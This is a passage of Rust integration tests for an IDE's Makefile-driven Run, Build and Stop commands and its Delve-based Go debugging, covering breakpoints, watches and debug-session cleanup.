            "run:\n\t@echo started-$$((40+2)); sleep 30\n\nbuild:\n\t@echo built-$$((40+2))\n",
        )],
    );
    // Run configurations are gone; their file is left alone.
    let old = h.dir.join(".acky/run.toml");
    fs::create_dir_all(old.parent().unwrap()).unwrap();
    fs::write(&old, "[[config]]\nname = \"mine\"\n").unwrap();
    let ctx = h.ctx.clone();
    let can_stop =
        |h: &mut Harness| crate::commands::available(Cmd::Stop, &h.app.command_state(&ctx)).is_ok();
    assert!(!can_stop(&mut h));
    h.menu(Cmd::Run);
    assert_eq!(h.ws().layout.bottom, Some(BottomTool::Terminal));
    h.until("the program", |h| h.tab_text("run").contains("started-42"));
    assert!(can_stop(&mut h));
    // Again: the first is stopped before the second starts.
    let first = h.ws().terminal.tabs.last().unwrap().id;
    let tabs = h.ws().terminal.tabs.len();
    h.menu(Cmd::Run);
    h.until("a second tab", |h| h.ws().terminal.tabs.len() > tabs);
    assert!(!h.ws().terminal.is_busy(first), "ended first");
    h.until("the program again", |h| {
        let tab = h.ws().terminal.tabs.last_mut().unwrap();
        let lines = tab.session.as_mut().unwrap().screen_lines();
        lines.iter().any(|l| l.contains("started-42"))
    });
    h.menu(Cmd::Stop);
    h.until("it to stop", |h| !can_stop(h));
    let tab = h.ws().terminal.tabs.last().unwrap();
    assert!(tab.exited().is_none(), "the shell stays open");
    // ⌘B: the `build` target.
    h.menu(Cmd::Build);
    h.until("the build", |h| h.tab_text("build").contains("built-42"));
    assert!(old.exists());
}

#[test]
fn a_program_that_ignores_ctrl_c_is_killed_and_its_shell_kept() {
    let mut h = Harness::with_files(
        "run-stubborn",
        &[(
            "Makefile",
            "run:\n\t@trap '' INT; echo started-$$((40+2)); sleep 30 & wait; sleep 30\n",
        )],
    );
    h.menu(Cmd::Run);
    h.until("the program", |h| h.tab_text("run").contains("started-42"));
    h.menu(Cmd::Stop);
    h.until("it to end", |h| !h.tab_busy("run"));
    assert!(h.tab_exit("run").is_none());
}

#[test]
fn stop_is_only_for_what_run_and_debug_started() {
    let mut h = Harness::with_files(
        "run-after",
        &[("Makefile", "run:\n\t@echo done-$$((40+2))\n")],
    );
    h.menu(Cmd::Run);
    h.until("the program", |h| h.tab_text("run").contains("done-42"));
    h.until("make to finish", |h| !h.tab_busy("run"));
    h.frame(vec![]);
    // The same shell, used for something else.
    h.tab_type("run", "sleep 20\r");
    h.until("sleep", |h| h.tab_busy("run"));
    let ctx = h.ctx.clone();
    assert!(crate::commands::available(Cmd::Stop, &h.app.command_state(&ctx)).is_err());
}

#[test]
fn run_offers_a_target_and_build_works_without_one() {
    let mut h = Harness::with_files(
        "run-offer",
        &[
            ("go.mod", "module example.com/r\n\ngo 1.21\n"),
            ("main.go", DEBUG_MAIN),
            ("Makefile", "serve:\n\tgo run -race . --port 1\n"),
        ],
    );
    h.menu(Cmd::Run);
    h.settle();
    h.click("Cancel");
    h.menu(Cmd::Build);
    h.until("go build", |h| h.tab_exit("Build").is_some());
    assert_eq!(
        h.tab_exit("Build").as_deref(),
        Some("Process exited with code 0")
    );
    h.menu(Cmd::Run);
    h.settle();
    h.click("Add and Run");
    let made = fs::read_to_string(h.dir.join("Makefile")).unwrap();
    assert!(
        made.ends_with(
            "--port 1\n\n.PHONY: run\nrun: ## Run the program\n\tgo run -race . --port 1\n"
        ),
        "{made}"
    );
    h.until("a run tab", |h| {
        h.ws().terminal.tabs.iter().any(|t| t.spec.name == "run")
    });
    // Typing goes to the program, not the Makefile that just opened.
    h.settle();
    let ctx = h.ctx.clone();
    assert!(h.ws().terminal.has_focus(&ctx));
}

#[test]
fn a_marked_run_target_waits_for_its_arguments() {
    let mut h = Harness::with_files(
        "run-marked",
        &[("Makefile", "# ackyDevelop: param\nrun:\n\t@echo got-$(M)\n")],
    );
    h.menu(Cmd::Run);
    h.until("the command", |h| h.tab_text("run").contains("make run"));
    for _ in 0..30 {
        h.frame(vec![]);
        std::thread::sleep(std::time::Duration::from_millis(10));
    }
    assert!(!h.tab_text("run").contains("got-"), "not run until Enter");
}

#[test]
fn run_configurations_are_gone() {
    let mut h = go_project("run-no-configs");
    h.settle();
    for label in ["Run configurations", "Edit Configurations…"] {
        assert!(!h.has_label_text(label), "{label}");
    }
    let shown = |n: &accesskit::Node, what: &str| n.label().is_some_and(|l| l.contains(what));
    assert!(!h.nodes.iter().any(|(_, n)| shown(n, "Configuration")));
    // The dropdown showed the one selected.
    assert!(!h.nodes.iter().any(|(_, n)| shown(n, "go run .")));
    assert!(h.has_button("Run") && h.has_button("Debug"));
}

#[test]
fn gutter_clicks_toggle_breakpoints_and_they_are_saved() {
    let mut h = go_project("breakpoints");
    let (run, cw) = h.text_run("\t\ttotal += i").expect("row");
    // The run lane sits a little after the line numbers (Gutter::run).
    let lane_x = run.x0 - 3.8 * cw;
    let pos = egui::pos2(lane_x as f32, ((run.y0 + run.y1) / 2.0) as f32);
    let click = |h: &mut Harness| {
        for pressed in [true, false] {
            h.frame(vec![
                Event::PointerMoved(pos),
                Event::PointerButton {
                    pos,
                    button: egui::PointerButton::Primary,
                    pressed,
                    modifiers: Modifiers::NONE,
                },
            ]);
        }
        h.frame(vec![]);
    };
    click(&mut h);
    let main = h.dir.join("main.go");
    assert_eq!(
        h.ws()
            .breakpoints
            .get(&main)
            .map(|l| l.iter().copied().collect::<Vec<_>>()),
        Some(vec![7])
    );
    assert_eq!(
        crate::dap::load_breakpoints(&h.dir.clone()),
        h.ws().breakpoints.clone()
    );
    click(&mut h);
    assert!(
        h.ws().breakpoints.get(&main).is_none_or(|l| l.is_empty()),
        "toggled off"
    );
}

impl Harness {
    /// main.go's breakpoints: (in the app, saved on disk).
    fn breakpoints(&mut self) -> (Vec<usize>, Vec<usize>) {
        let main = self.dir.join("main.go");
        let of = |b: &crate::dap::Breakpoints| {
            b.get(&main)
                .map(|l| l.iter().copied().collect())
                .unwrap_or_default()
        };
        let saved = of(&crate::dap::load_breakpoints(&self.dir));
        (of(&self.ws().breakpoints), saved)
    }

    /// Type a new line at the top of main.go.
    fn line_at_top(&mut self, text: &str) {
        self.doc_named("main.go").go_to_position(0, 0);
        self.frame(vec![]);
        self.type_line(text);
        self.frame(vec![]);
    }
}

#[test]
fn breakpoints_follow_edits_saves_and_outside_changes() {
    let mut h = go_project("breakpoints-follow");
    let main = h.dir.join("main.go");
    h.ws().editor.breakpoint_toggle = Some((main.clone(), 7));
    h.frame(vec![]);
    assert_eq!(h.breakpoints(), (vec![7], vec![7]));
    // Unsaved: it moves in the editor; the saved line still fits the file.
    h.line_at_top("// one");
    assert!(h.doc_text().starts_with("// one\n"), "{}", h.doc_text());
    assert_eq!(h.breakpoints(), (vec![8], vec![7]));
    h.shortcut(Key::S);
    h.frame(vec![]);
    assert_eq!(h.breakpoints(), (vec![8], vec![8]));
    // Edits thrown away with the tab take its moves with them.
    h.line_at_top("// two");
    assert_eq!(h.breakpoints(), (vec![9], vec![8]));
    h.shortcut(Key::W);
    h.settle();
    h.click("Don’t Save");
    h.frame(vec![]);
    assert_eq!(h.breakpoints(), (vec![8], vec![8]));
    // Changed by something else while open: matched line by line.
    h.ws().editor.open(&main);
    h.frame(vec![]);
    let text = h.file();
    fs::write(&main, format!("// three\n// four\n{text}")).unwrap();
    h.wait(3.0);
    h.frame(vec![]);
    assert!(h.doc_text().starts_with("// three"), "reloaded");
    assert_eq!(h.breakpoints(), (vec![10], vec![10]));
}

#[test]
fn editing_while_debugging_keeps_to_the_running_programs_lines() {
    if crate::dap::find_dlv("").is_none() {
        return;
    }
    let mut h = go_project("debug-edit");
    let main = h.dir.join("main.go");
    h.ws()
        .breakpoints
        .entry(main.clone())
        .or_default()
        .insert(5); // total := 0
    h.menu(Cmd::Debug);
    let stopped = |h: &mut Harness, line: usize| {
        h.debug_until("stop", |h| h.paused_at() == Some(line));
    };
    stopped(&mut h, 5);
    assert_eq!(h.doc_named("main.go").paused_line(), Some(5));
    // A new line at the top: the paused line and breakpoint move with it.
    h.line_at_top("// new");
    assert_eq!(h.doc_named("main.go").paused_line(), Some(6));
    assert_eq!(h.breakpoints().0, [6]);
    // "fmt.Println" is line 10 now; in the running program it's line 9.
    h.ws().editor.breakpoint_toggle = Some((main.clone(), 10));
    h.frame(vec![]);
    h.ws().debug.as_ref().unwrap().debugger.continue_();
    stopped(&mut h, 9);
    assert_eq!(h.doc_named("main.go").paused_line(), Some(10));
    assert_eq!(h.doc_named("main.go").cursor.0, 11, "caret on that line");
    h.ws().debug.as_ref().unwrap().debugger.stop();
}

#[test]
fn debugging_stops_at_a_breakpoint_steps_and_finishes() {
    if crate::dap::find_dlv("").is_none() {
        return;
    }
    let mut h = go_project("debug-flow");
    let main = h.dir.join("main.go");
    h.ws()
        .breakpoints
        .entry(main.clone())
        .or_default()
        .insert(7);
    h.menu(Cmd::Debug);
    h.debug_until("stop", |h| h.paused_at() == Some(7));
    assert_eq!(h.ws().layout.bottom, Some(BottomTool::Debug));
    // The editor shows where it stopped.
    let doc = h.doc_named("main.go");
    assert_eq!(doc.cursor.0, 8, "caret on the paused line");
    let d = h.ws().debug.as_ref().unwrap().debugger.clone();
    h.debug_until("locals", |_| d.locals().is_some());
    let total = d
        .locals()
        .unwrap()
        .into_iter()
        .find(|v| v.name == "total")
        .unwrap();
    assert_eq!(total.value, "0");
    for _ in 0..2 {
        let before = d.version();
        d.step_over();
        h.debug_until("a step", |_| {
            d.version() != before && d.position().is_some()
        });
    }
    // Clear the breakpoint from the gutter's side and run to the end.
    h.ws().editor.breakpoint_toggle = Some((main.clone(), 7));
    h.frame(vec![]);
    d.continue_();
    h.debug_until("the end", |_| !d.live());
    assert!(h.tab_text("debug").contains("total 6"));
    h.debug_until("make to finish", |h| !h.tab_busy("debug"));
    let ctx = h.ctx.clone();
    assert!(
        crate::commands::available(Cmd::Stop, &h.app.command_state(&ctx)).is_err(),
        "nothing left to stop"
    );
}

#[test]
fn the_title_bar_opens_the_debug_window_and_offers_the_debugger() {
    let mut h = go_project("title-debug");
    h.ws().layout.bottom = None;
    h.frame(vec![]);
    h.settle();
    // D: the Debug window, on and off.
    h.click("Debug window (⌘5)");
    assert_eq!(h.ws().layout.bottom, Some(BottomTool::Debug));
    h.click("Debug window (⌘5)");
    assert_eq!(h.ws().layout.bottom, None);
    // C: Debug runs the Makefile's debug target (here without Delve, so it
    // offers to install it).
    h.app.settings.languages.dlv_path = "/no/such/dlv".into();
    h.click("Debug");
    h.settle();
    assert!(h.has_button("Install in Terminal"));
}

// ---- `make debug` in a terminal (#60) ------------------------------------------

/// A program that starts up, says hello and reads a name, in the terminal.
const ASK_MAIN: &str = "package main\n\nimport (\n\t\"bufio\"\n\t\"fmt\"\n\t\"os\"\n)\n\nvar greeting = \"\"\n\nfunc init() {\n\tgreeting = \"hello\"\n}\n\nfunc main() {\n\tfmt.Println(\"name please\")\n\tname, _ := bufio.NewReader(os.Stdin).ReadString('\\n')\n\tfmt.Print(greeting, \" \", name)\n}\n";

/// Runs the debugger like the target #60 adds, its build in `.build/`.
const DEBUG_MAKEFILE: &str = "DLV ?= dlv\n\nbuild:\n\tgo build ./...\n\ndebug: ## Run under the debugger\n\tmkdir -p .build\n\t$(DLV) debug . --headless --listen=127.0.0.1:0 --output=\"$(CURDIR)/.build/app-$$$$\"\n";

impl Harness {
    /// Like [`Harness::until`], for a debugger that has to build first.
    fn debug_until(&mut self, what: &str, done: impl Fn(&mut Harness) -> bool) {
        let start = std::time::Instant::now();
        while !done(self) {
            if start.elapsed() > std::time::Duration::from_secs(120) {
                let run = self.ws().debug.as_ref().map(|s| s.debugger.run());
                let tabs: Vec<String> = self
                    .ws()
                    .terminal
                    .tabs
                    .iter_mut()
                    .filter_map(|t| Some(t.session.as_mut()?.screen_lines().join("\n")))
                    .collect();
                panic!("debugger: no {what}; {run:?}\n{}", tabs.join("\n---\n"));
            }
            std::thread::sleep(std::time::Duration::from_millis(20));
            self.frame(vec![]);
        }
        self.frame(vec![]);
    }

    /// The 0-based line the debugger is stopped on.
    fn paused_at(&mut self) -> Option<usize> {
        let d = &self.ws().debug.as_ref()?.debugger;
        d.position().map(|(_, line)| line)
    }

    fn debug_ended(&mut self) -> bool {
        self.ws()
            .debug
            .as_ref()
            .is_some_and(|s| matches!(s.debugger.run(), crate::dap::Run::Ended(_)))
    }

    /// Something is running in the tab (its shell isn't at the prompt).
    fn tab_busy(&mut self, name: &str) -> bool {
        let tabs = &self.ws().terminal.tabs;
        let id = tabs.iter().find(|t| t.spec.name == name).map(|t| t.id);
        id.is_some_and(|id| self.ws().terminal.is_busy(id))
    }

    /// Type into a terminal tab.
    fn tab_type(&mut self, name: &str, text: &str) {
        let tabs = &mut self.ws().terminal.tabs;
        let tab = tabs.iter_mut().find(|t| t.spec.name == name);
        tab.unwrap()
            .session
            .as_mut()
            .unwrap()
            .write(text.as_bytes());
    }

    /// The debug builds left behind.
    fn debug_builds(&self) -> usize {
        fs::read_dir(self.dir.join(".build")).map_or(0, Iterator::count)
    }
}

/// `main.go`, a Makefile with a `debug` target, and a breakpoint on each of
/// `lines`. None without Delve.
fn debug_project(name: &str, main: &str, lines: &[usize]) -> Option<Harness> {
    crate::dap::find_dlv("")?;
    let mut h = Harness::with_files(
        name,
        &[
            ("go.mod", "module example.com/r\n\ngo 1.21\n"),
            ("main.go", main),
            ("Makefile", DEBUG_MAKEFILE),
        ],
    );
    let path = h.dir.join("main.go");
    h.ws()
        .breakpoints
        .entry(path)
        .or_default()
        .extend(lines.iter().copied());
    h.frame(vec![]);
    Some(h)
}

#[test]
fn make_debug_stops_in_startup_code_and_the_program_stays_in_the_terminal() {
    // greeting = "hello", in init.
    let Some(mut h) = debug_project("make-debug", ASK_MAIN, &[11]) else {
        return;
    };
    // Unsaved edits are saved first, so they're in the build.
    h.doc_named("main.go").go_to_position(12, 1);
    h.type_line("");
    assert!(h.ws().editor.any_dirty());
    h.app
        .handle(&h.ctx.clone(), Action::RunMakeTarget("debug".into()));
    assert!(!h.ws().editor.any_dirty(), "saved before building");
    h.debug_until("stop in init", |h| h.paused_at() == Some(11));
    assert_eq!(h.ws().layout.bottom, Some(BottomTool::Debug));
    assert_eq!(h.doc_named("main.go").paused_line(), Some(11));
    let ctx = h.ctx.clone();
    assert!(crate::commands::available(Cmd::Stop, &h.app.command_state(&ctx)).is_ok());
    // A link to the terminal stands where the console was.
    assert!(!h.has_label_text("Console"));
    h.click("Output in “debug”");
    assert_eq!(h.ws().layout.bottom, Some(BottomTool::Terminal));
    let shown = h.ws().terminal.active;
    assert_eq!(h.ws().terminal.tabs[shown].spec.name, "debug");
    assert!(
        h.ws().debug.as_ref().unwrap().debugger.live(),
        "still going"
    );
    // The program prints to the terminal and reads what's typed there.
    h.ws().debug.as_ref().unwrap().debugger.continue_();
    h.debug_until("the prompt", |h| {
        h.tab_text("debug").contains("name please")
    });
    h.tab_type("debug", "ackers\r");
    h.debug_until("the end", Harness::debug_ended);
    assert!(h.tab_text("debug").contains("hello ackers"));
    h.debug_until("make to finish", |h| !h.tab_busy("debug"));
    assert_eq!(h.debug_builds(), 0, "Delve deletes its build");
}

#[test]
fn make_debug_typed_by_hand_is_noticed_and_stop_ends_everything() {
    // name, _ := …
    let Some(mut h) = debug_project("make-debug-typed", ASK_MAIN, &[16]) else {
        return;
    };
    h.menu(Cmd::NewTerminal);
    h.until("a prompt", |h| !h.tab_text("Local").trim().is_empty());
    std::thread::sleep(std::time::Duration::from_millis(300));
    h.tab_type("Local", "make debug\r");
    h.debug_until("stop in main", |h| h.paused_at() == Some(16));
    h.menu(Cmd::Stop);
    h.debug_until("the session to end", Harness::debug_ended);
    h.debug_until("make to finish", |h| !h.tab_busy("Local"));
    assert_eq!(h.debug_builds(), 0);
    assert!(h.tab_exit("Local").is_none(), "the shell stays open");
}

impl Harness {
    /// Press and release a mouse button at `pos`, `times` times.
    fn mouse(&mut self, pos: egui::Pos2, button: egui::PointerButton, times: usize) {
        for pressed in [true, false].repeat(times) {
            self.frame(vec![
                Event::PointerMoved(pos),
                Event::PointerButton {
                    pos,
                    button,
                    pressed,
                    modifiers: Modifiers::NONE,
                },
            ]);
        }
        self.frame(vec![]);
    }

    /// Right-click the first text on screen starting with `text`.
    fn right_click_text(&mut self, text: &str) {
        let starts = |t: Option<&str>| t.is_some_and(|t| t.starts_with(text));
        let b = self
            .nodes
            .iter()
            .filter(|(_, n)| starts(n.label()) || starts(n.value()))
            .find_map(|(_, n)| n.bounds())
            .unwrap_or_else(|| panic!("no {text} on screen"));
        let pos = egui::pos2(b.x0 as f32 + 6.0, ((b.y0 + b.y1) / 2.0) as f32);
        self.mouse(pos, egui::PointerButton::Secondary, 1);
        self.settle();
    }
}

#[test]
fn clicking_a_line_number_toggles_a_breakpoint() {
    let mut h = go_project("breakpoints-numbers");
    let main = h.dir.join("main.go");
    let (run, cw) = h.text_run("\t\ttotal += i").expect("row");
    // The last digit of the line number.
    let pos = egui::pos2((run.x0 - 5.1 * cw) as f32, ((run.y0 + run.y1) / 2.0) as f32);
    let left = egui::PointerButton::Primary;
    let lines = |h: &mut Harness| h.ws().breakpoints.get(&main).cloned().unwrap_or_default();
    let before = h.doc_named("main.go").selections();
    h.mouse(pos, left, 1);
    assert_eq!(lines(&mut h), [7].into());
    // Quick clicks each toggle it; none of them selects text.
    h.mouse(pos, left, 2);
    assert_eq!(lines(&mut h), [7].into());
    h.mouse(pos, left, 1);
    assert!(lines(&mut h).is_empty());
    assert_eq!(h.doc_named("main.go").selections(), before);
}

const WATCH_MAIN: &str = "package main\n\ntype user struct{ Name string }\n\nfunc main() {\n\tu := &user{\"ada\"}\n\tprintln(u.Name)\n}\n";

#[test]
fn variables_are_added_to_the_watches_by_right_clicking() {
    let Some(mut h) = debug_project("debug-watch-menu", WATCH_MAIN, &[6]) else {
        return;
    };
    let left = egui::PointerButton::Primary;
    // Nothing to offer until something is being debugged.
    let (row, cw) = h.text_run("\tprintln(u.Name)").expect("row");
    let at = |cells: f64| {
        egui::pos2(
            (row.x0 + cells * cw) as f32,
            ((row.y0 + row.y1) / 2.0) as f32,
        )
    };
    // A tab is 4 cells, then `println(u.Na`.
    let name = at(4.0 + 11.5);
    h.mouse(name, egui::PointerButton::Secondary, 1);
    h.settle();
    assert!(!h.has_button("Add “u.Name” to Watches"));

    h.menu(Cmd::Debug);
    h.debug_until("stop in main", |h| h.paused_at() == Some(6));
    h.until("variables", |h| {
        h.nodes.iter().any(|(_, n)| {
            n.label()
                .or(n.value())
                .is_some_and(|l| l.starts_with("u = "))
        })
    });
    // In the Variables list.
    h.right_click_text("u = ");
    h.click("Add to Watches");
    assert_eq!(h.ws().watches.list, ["u"]);
    assert_eq!(crate::dap::load_watches(&h.dir.clone()), ["u"]);
    // A field inside it is watched by its full name.
    let field = |h: &mut Harness| {
        let d = h.ws().debug.as_ref().unwrap().debugger.clone();
        let mut vars = d.locals().unwrap_or_default();
        while let Some(v) = vars.pop() {
            if v.name == "Name" {
                return Some(v.expr);
            }
            d.expand(v.children);
            vars.extend(d.children(v.children).unwrap_or_default());
        }
        None
    };
    h.until("the field", |h| field(h).is_some());
    let expr = field(&mut h).unwrap();
    assert!(expr.starts_with('u') || expr.contains("(*u)"), "{expr}");
    assert!(expr.ends_with(".Name"), "{expr}");
    // In the code: the whole of `u.Name`, with another tool showing.
    h.ws().layout.show_bottom(BottomTool::Find);
    h.settle();
    h.mouse(name, egui::PointerButton::Secondary, 1);
    h.settle();
    h.click("Add “u.Name” to Watches");
    h.settle();
    assert_eq!(h.ws().watches.list, ["u", "u.Name"]);
    assert_eq!(crate::dap::load_watches(&h.dir.clone()), ["u", "u.Name"]);
    assert_eq!(h.ws().layout.bottom, Some(BottomTool::Debug), "shows it");
    h.until("its value", |h| {
        let d = &h.ws().debug.as_ref().unwrap().debugger;
        matches!(d.watch("u.Name"), Some(Ok(v)) if v.value.contains("ada"))
    });
    // Again changes nothing, and a function can't be watched.
    h.mouse(name, egui::PointerButton::Secondary, 1);
    h.settle();
    h.click("Add “u.Name” to Watches");
    assert_eq!(h.ws().watches.list.len(), 2);
    h.mouse(at(4.0 + 2.5), egui::PointerButton::Secondary, 1);
    h.settle();
    assert!(!h.has_button("Add “println” to Watches"));
    h.mouse(name, left, 1);
    h.menu(Cmd::Stop);
    h.debug_until("the end", |h| h.debug_ended() && !h.tab_busy("debug"));
}

#[test]
fn resume_shows_the_program_running_and_pause_stops_it_again() {
    use crate::dap::Run;
    let Some(mut h) = debug_project("debug-resume", ASK_MAIN, &[11]) else {
        return;
    };
    h.menu(Cmd::Debug);
    h.debug_until("stop in init", |h| h.paused_at() == Some(11));
    // The panel's button, not the title bar's Run.
    let resume = h.nodes.iter().find(|(_, n)| {
        n.label() == Some(egui_phosphor::regular::PLAY) && n.bounds().is_some_and(|b| b.y0 > 100.0)
    });
    let resume = resume.map(|(id, _)| *id).expect("Resume");
    h.press_node(resume);
    h.debug_until("the prompt", |h| {
        h.tab_text("debug").contains("name please")
    });
    // Waiting for input, it's running, not paused.
    let run = |h: &mut Harness| h.ws().debug.as_ref().unwrap().debugger.run();
    h.until("it to show as running", |h| run(h) == Run::Running);
    assert_eq!(h.paused_at(), None);
    assert_eq!(h.doc_named("main.go").paused_line(), None);
    h.ws().debug.as_ref().unwrap().debugger.pause();
    h.until("it to pause", |h| matches!(run(h), Run::Stopped { .. }));
    h.menu(Cmd::Stop);
    h.debug_until("the end", |h| h.debug_ended() && !h.tab_busy("debug"));
}

#[test]
fn ctrl_c_in_the_terminal_ends_the_debug_session() {
    let Some(mut h) = debug_project("make-debug-ctrl-c", ASK_MAIN, &[]) else {
        return;
    };
    h.app
        .handle(&h.ctx.clone(), Action::RunMakeTarget("debug".into()));
    h.debug_until("the prompt", |h| {
        h.tab_text("debug").contains("name please")
    });
    h.tab_type("debug", "\u{3}");
    h.debug_until("the session to end", Harness::debug_ended);
    h.debug_until("make to finish", |h| !h.tab_busy("debug"));
    assert_eq!(h.debug_builds(), 0);
}

#[test]
fn closing_the_tab_or_the_project_ends_the_debug_session_and_its_build() {
    let Some(mut h) = debug_project("make-debug-close", ASK_MAIN, &[16]) else {
        return;
    };
    let start = |h: &mut Harness| {
        h.app
            .handle(&h.ctx.clone(), Action::RunMakeTarget("debug".into()));
        h.debug_until("stop in main", |h| h.paused_at() == Some(16));
        assert_eq!(h.debug_builds(), 1);
    };
    start(&mut h);
    let id = h.ws().terminal.tabs.last().unwrap().id;
    h.ws().terminal.close(id);
    h.debug_until("the session to end", Harness::debug_ended);
    h.debug_until("the build to go", |h| h.debug_builds() == 0);
    start(&mut h);
    h.app.handle(&h.ctx.clone(), Action::CloseProject);
    assert_eq!(h.debug_builds(), 0, "gone once the project has closed");
}

#[test]
fn a_build_that_fails_shows_in_the_terminal_and_nothing_waits_for_it() {
    let Some(mut h) = debug_project(
        "make-debug-broken",
        "package main\n\nfunc main() {\n\tnope()\n}\n",
        &[],
    ) else {
        return;
    };
    h.app
        .handle(&h.ctx.clone(), Action::RunMakeTarget("debug".into()));
    h.debug_until("the error", |h| {
        h.tab_text("debug").contains("undefined: nope")
    });
    h.debug_until("make to finish", |h| !h.tab_busy("debug"));
    assert_eq!(h.ws().layout.bottom, Some(BottomTool::Terminal));
    assert!(h.ws().debug.is_none());
    let ctx = h.ctx.clone();
    assert!(
        crate::commands::available(Cmd::Stop, &h.app.command_state(&ctx)).is_err(),
        "nothing left to stop"
    );
}

#[test]
fn a_second_session_typed_by_hand_takes_over_from_the_first() {
    let Some(mut h) = debug_project("make-debug-over", ASK_MAIN, &[16]) else {
        return;
    };
    h.menu(Cmd::Debug);
    h.debug_until("the first stop", |h| h.paused_at() == Some(16));
    let session = h.ws().debug.as_ref().unwrap();
    let (first, tab) = (session.debugger.clone(), session.tab);
    // The first is still paused while this one builds.
    h.tab_type("Local", "make debug\r");
    h.debug_until("the second stop", |h| {
        let ws = h.ws();
        ws.debug.as_ref().unwrap().tab != tab && h.paused_at() == Some(16)
    });
    h.debug_until("the first to end", |_| !first.live());
    h.debug_until("its make to finish", |h| !h.tab_busy("debug"));
    assert_eq!(h.paused_at(), Some(16), "the second is untouched");
    assert_eq!(h.debug_builds(), 1, "and so is its build");
}

#[test]
fn starting_another_debug_session_ends_the_first() {
    let Some(mut h) = debug_project("make-debug-twice", ASK_MAIN, &[16]) else {
        return;
    };
    h.menu(Cmd::Debug);
    h.debug_until("the first stop", |h| h.paused_at() == Some(16));
    let session = h.ws().debug.as_ref().unwrap();
    let (first, tab) = (session.debugger.clone(), session.tab);
    // 🐞 again.
    h.menu(Cmd::Debug);
    h.debug_until("the second stop", |h| {
        let ws = h.ws();
        ws.debug.as_ref().unwrap().tab != tab && h.paused_at() == Some(16)
    });
    assert!(!first.live(), "{:?}", first.run());
    h.debug_until("one build", |h| h.debug_builds() == 1);
    h.menu(Cmd::Stop);
    h.debug_until("none", |h| h.debug_builds() == 0);
}

#[test]
fn tests_can_be_debugged_with_the_makefiles_environment() {
    if crate::dap::find_dlv("").is_none() {
        return;
    }
    let makefile = "include .env\nexport\nexport LEVEL = high\n\ndebug-test:\n\t$(DLV) test . --headless --listen=127.0.0.1:0 --output=/tmp/acky-test-$$$$ -- -test.run TestEnv\n";
    let test = "package r\n\nimport (\n\t\"os\"\n\t\"testing\"\n)\n\nfunc TestEnv(t *testing.T) {\n\tgot := os.Getenv(\"LEVEL\") + os.Getenv(\"NAME\")\n\tt.Log(got)\n}\n";
    let mut h = Harness::with_files(
        "make-debug-test",
        &[
            ("go.mod", "module example.com/r\n\ngo 1.21\n"),
            ("main.go", "package r\n"),
            ("env_test.go", test),
            (".env", "NAME=ada\n"),
            ("Makefile", makefile),
        ],
    );
    let path = h.dir.join("env_test.go");
    h.ws().breakpoints.entry(path).or_default().insert(9);
    h.menu(Cmd::Debug);
    h.debug_until("stop in the test", |h| h.paused_at() == Some(9));
    let d = h.ws().debug.as_ref().unwrap().debugger.clone();
    h.debug_until("locals", |_| d.locals().is_some());
    let locals = d.locals().unwrap();
    let got = locals.iter().find(|v| v.name == "got").unwrap();
    assert_eq!(got.value, "\"highada\"");
    h.menu(Cmd::Stop);
    h.debug_until("make to finish", |h| !h.tab_busy("debug-test"));
}

#[test]
fn watches_show_their_values_at_each_stop_and_are_kept() {
    // total += i, and fmt.Println.
    let Some(mut h) = debug_project("make-debug-watch", DEBUG_MAIN, &[7, 9]) else {
        return;
    };
    h.menu(Cmd::Debug);
    h.debug_until("stop", |h| h.paused_at() == Some(7));
    let add = |h: &mut Harness, expr: &str| {
        let field = h
            .nodes
            .iter()
            .find(|(_, n)| {
                n.role() == accesskit::Role::TextInput && n.label() == Some("Add a watch")
            })
            .map(|(id, _)| *id)
            .expect("the field");
        h.frame(vec![Event::AccessKitActionRequest(
            accesskit::ActionRequest {
                action: accesskit::Action::Focus,
                target_tree: accesskit::TreeId::ROOT,
                target_node: field,
                data: None,
            },
        )]);
        h.frame(vec![]);
        h.type_line(expr);
        h.frame(vec![]);
    };
    let shows = |h: &Harness, what: &str| {
        let text = |n: &accesskit::Node| n.value().or(n.label()).unwrap_or_default().to_owned();
        h.nodes.iter().any(|(_, n)| text(n).starts_with(what))
    };
    add(&mut h, "total + i*100");
    h.debug_until("its value", |h| shows(h, "total + i*100 = 100"));
    // i belongs to the loop.
    add(&mut h, "i");
    h.debug_until("its value", |h| shows(h, "i = 1"));
    let main = h.dir.join("main.go");
    h.ws().editor.breakpoint_toggle = Some((main, 7));
    h.frame(vec![]);
    h.ws().debug.as_ref().unwrap().debugger.continue_();
    h.debug_until("the next stop", |h| h.paused_at() == Some(9));
    h.debug_until("i is out of reach", |h| {
        shows(h, "i   Nothing called i in this function")
    });
    // A long value is cut to its column, not drawn over the next one.
    h.ws()
        .watches
        .list
        .push("\"0123456789\" + \"0123456789\" + \"0123456789\" + \"0123456789\"".into());
    h.debug_until("the long one", |h| shows(h, "\"0123456789\" + "));
    let widest = |h: &Harness| {
        let nodes = h.nodes.iter().filter_map(|(_, n)| n.bounds());
        nodes.map(|b| b.x1).fold(0.0, f64::max)
    };
    assert!(widest(&h) <= 1200.0, "{}", widest(&h));
    h.ws().watches.list.pop();
    h.frame(vec![]);
    // Kept for next time; removed with its button.
    let dir = h.dir.clone();
    assert_eq!(crate::dap::load_watches(&dir), ["total + i*100", "i"]);
    h.click("Remove total + i*100");
    assert_eq!(crate::dap::load_watches(&dir), ["i"]);
    assert!(!shows(&h, "total + i*100"));
    h.app.reopen(&h.ctx.clone(), dir);
    h.frame(vec![]);
    assert_eq!(h.ws().watches.list, ["i"]);
}

/// A Go project whose Makefile can't debug yet.
fn undebuggable(name: &str, files: &[(&str, &str)]) -> Harness {
    let mut all = vec![("go.mod", "module example.com/r\n\ngo 1.21\n")];
    all.extend(files);
    Harness::with_files(name, &all)
}

fn make_menu() -> String {
    format!("make {}", egui_phosphor::regular::CARET_DOWN)
}

#[test]
fn the_bug_button_adds_the_debug_target_and_starts_it() {
    let makefile = "run:\n\tgo run . --loud\n";
    let mut h = undebuggable(
        "offer-debug",
        &[("main.go", DEBUG_MAIN), ("Makefile", makefile)],
    );
    let path = h.dir.join("Makefile");
    let on_disk = |h: &Harness| fs::read_to_string(h.dir.join("Makefile")).unwrap();
    h.menu(Cmd::Debug);
    h.settle();
    // It shows the lines first, and Cancel changes nothing.
    assert!(
        h.nodes.iter().any(|(_, n)| {
            let text = n.value().or(n.label()).unwrap_or_default();
            text.contains("DEBUG_ARGS  ?= --loud") && text.contains("--headless")
        }),
        "the lines to add"
    );
    h.click("Cancel");
    assert_eq!(on_disk(&h), makefile);
    h.menu(Cmd::Debug);
    h.settle();
    let main = h.dir.join("main.go");
    h.ws().breakpoints.entry(main).or_default().insert(5);
    h.click("Add and Debug");
    let added = on_disk(&h);
